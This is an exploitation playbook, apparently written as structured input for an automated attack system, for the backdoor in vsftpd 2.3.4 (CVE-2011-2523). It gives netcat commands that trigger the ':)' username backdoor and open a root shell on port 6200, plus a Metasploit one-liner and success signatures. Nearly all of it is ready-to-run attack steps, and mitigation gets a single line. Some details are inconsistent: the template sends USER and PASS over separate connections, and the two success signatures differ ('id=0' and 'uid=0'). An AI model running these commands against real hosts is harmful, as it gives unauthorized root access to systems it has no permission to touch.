---
service: "vsftpd 2.3.4"
attack_type: "backdoor_trigger"
success_rate: 0.92
tools: ["nmap", "netcat", "telnet"]
ports: [21]
prerequisites: ["FTP service accessible", "Backdoor triggerable"]
exploit_template: "echo 'USER user:)' | nc {target_ip} 21 && echo 'PASS pass' | nc {target_ip} 21 && nc {target_ip} 6200"
validation_signature: "id=0(root)"
mitigation: "Upgrade to vsftpd 3.0+"
cve_ids: ["CVE-2011-2523"]
---

# vsftpd 2.3.4 Backdoor Exploitation Playbook

This playbook covers exploitation of the vsftpd 2.3.4 backdoor vulnerability.
The backdoor was inserted into the vsftpd-2.3.4.tar.gz archive between
June 30th 2011 and July 1st 2011.

## Overview

The backdoor allows remote code execution by triggering a shell listener
on port 6200 when a specific username pattern is used during FTP login.

## Step 1: Verify service

Command: `nmap -sV -p 21 {target_ip}`

Expected output:
```
21/tcp open  ftp     vsftpd 2.3.4
```

Verify the exact version is 2.3.4.

## Step 2: Trigger backdoor

The backdoor is triggered by sending a username containing `:)` (smiley).

Command: `echo "USER user:)" | nc {target_ip} 21`

Then send any password:

Command: `echo "PASS pass" | nc {target_ip} 21`

This triggers the backdoor listener on port 6200.

## Step 3: Connect to shell

Command: `nc {target_ip} 6200`

Expected: Root shell prompt

Alternative using Metasploit:

```
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS {target_ip}; run"
```

## Validation

Success signatures:
- "uid=0(root)" in id command output
- Shell prompt received on port 6200
- "Command shell session [0-9]+ opened" in Metasploit

## Failure Modes

1. **Connection refused on port 6200**: Backdoor not compiled in or already used
2. **Version mismatch**: Only affects 2.3.4
3. **Firewall blocking 6200**: Egress filtering may block backdoor port

## References

- https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor
- CVE-2011-2523
